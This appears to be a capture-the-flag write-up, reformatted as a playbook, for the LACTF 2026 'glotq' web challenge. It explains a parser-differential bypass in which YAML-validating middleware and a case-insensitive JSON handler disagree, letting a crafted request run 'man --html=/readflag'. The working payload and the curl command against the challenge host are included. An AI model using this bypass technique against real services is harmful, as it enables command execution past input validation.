# glotq Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E143D525961E1BD`
> Repository: hax1ng/LACTF2026
> Original path: web/glotq/README.md
> Source: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/glotq/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LACTF 2026
**Difficulty:** 

## Description

We're given a Go web application that provides "jq / yq / xq as a service" - basically a wrapper around command-line tools for processing JSON, YAML, and XML. The hint says to "solve this locally first", which is always a good sign that we need to dig into the source code.

## Concept

We're given a Go web application that provides "jq / yq / xq as a service" - basically a wrapper around command-line tools for processing JSON, YAML, and XML. The hint says to "solve this locally first", which is always a good sign that we need to dig into the source code.

## Objective

Reproduce the documented solution for glotq Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Understanding the Application
- The Man Command Restriction
- Finding the Polyglot
- The Execution Vector

## Tools

curl, strings, dig

## Phases

### analysis: Understanding the Application

The app has three endpoints: /json - runs jq or man /yaml - runs yq or man /xml - runs xq or man There's also a SecurityMiddleware that validates requests before they reach the handlers. The interesting part is how it decides which parser to use: But here's the thing - the handlers don't care about Content-Type. They just parse based on which endpoint you hit: /json → always parses as JSON /yaml → always parses as YAML /xml → always parses as XML This is a classic parser differential vulnerabili

```go
// Middleware checks Content-Type header to decide how to parse
switch {
case strings.Contains(contentType, "application/json"):
    // parse as JSON
case strings.Contains(contentType, "application/yaml"):
    // parse as YAML
case strings.Contains(contentType, "application/xml"):
    // parse as XML
}
```

### analysis: The Man Command Restriction

The middleware has special restrictions for the man command: So we can only run man jq, man yq, or man xq. Or can we?

```go
if command == "man" {
    if len(args) != 1 {
        http.Error(w, "Man command requires exactly one argument", http.StatusForbidden)
        return
    }
    allowedManArgs := map[string]bool{"jq": true, "yq": true, "xq": true}
    if !allowedManArgs[args[0]] {
        http.Error(w, "Man command argument must be jq, yq, or xq", http.StatusForbidden)
        return
    }
}
```

### analysis: Finding the Polyglot

I needed to find a payload where: YAML parser sees: args = ["jq"] (passes middleware check) JSON parser sees: args = ["something", "malicious"] (gets executed) After a lot of testing, I discovered a key difference between Go's encoding/json and gopkg.in/yaml.v3: JSON uses case-insensitive key matching, YAML uses exact case matching. This means with a payload like: YAML only matches the lowercase args (because the struct tag is yaml:"args") → sees ["jq"] JSON matches both args and Args case-insen

```go
type Payload struct {
    Command string   `json:"command" yaml:"command"`
    Args    []string `json:"args" yaml:"args"`
}

body := []byte(`{"command":"man","args":["jq"],"Args":["--html=/readflag","jq"]}`)

// JSON sees: args=[--html=/readflag jq]
// YAML sees: args=[jq]
```

**Expected:** {"command":"man","args":["jq"],"Args":["--html=/readflag","jq"]}

### analysis: The Execution Vector

Now I needed a way to actually run /readflag. The obvious choice was man -P /readflag jq (using /readflag as a pager), but that doesn't work because pagers are skipped when stdout isn't a TTY. After checking man --help, I found the --html option: This executes the specified program as a "browser" to display HTML output - and it works even without a TTY!

Documented artifact:
-H, --html[=BROWSER]       use BROWSER to display HTML output

### analysis: The Execution Vector (command 2)

Now I needed a way to actually run /readflag. The obvious choice was man -P /readflag jq (using /readflag as a pager), but that doesn't work because pagers are skipped when stdout isn't a TTY. After checking man --help, I found the --html option: This executes the specified program as a "browser" to display HTML output - and it works even without a TTY!

```bash
man --html=/readflag jq
<REDACTED_FLAG>
```

### exploitation: The Final Exploit

Putting it all together: What happens: 1. Request goes to /json endpoint with Content-Type: application/yaml 2. Middleware parses as YAML, sees command="man" and args=["jq"] 3. Middleware validates: exactly 1 arg, value is "jq" - PASS! 4. Request reaches JSONHandler, which parses as JSON 5. JSON sees args=["--html=/readflag","jq"] (takes the capitalized Args) 6. Executes: man --html=/readflag jq 7. /readflag runs and outputs the flag

```bash
curl -s "https://glotq-egqzq.instancer.lac.tf/json" \
  -H 'Content-Type: application/yaml' \
  -d '{"command":"man","args":["jq"],"Args":["--html=/readflag","jq"]}'
```

### flag_recovery: Flag

The flag says it all - "POLYGLOT THE FLAG"!

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- Parser differentials are powerful.
- When middleware and handlers use different parsers, look for ways to make them interpret the same data differently.
- Go's JSON unmarshaler is case-insensitive for keys, but YAML is strict.
- This subtle difference led to the entire exploit.
- The -P pager option was a dead end, but --html saved the day.
- Always explore all available options.

## Source

- Repository: `hax1ng/LACTF2026`
- Path: `web/glotq/README.md`
- Commit: `53a87adf323c6e03326965f13b4286ea2867df82`
- URL: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/glotq/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
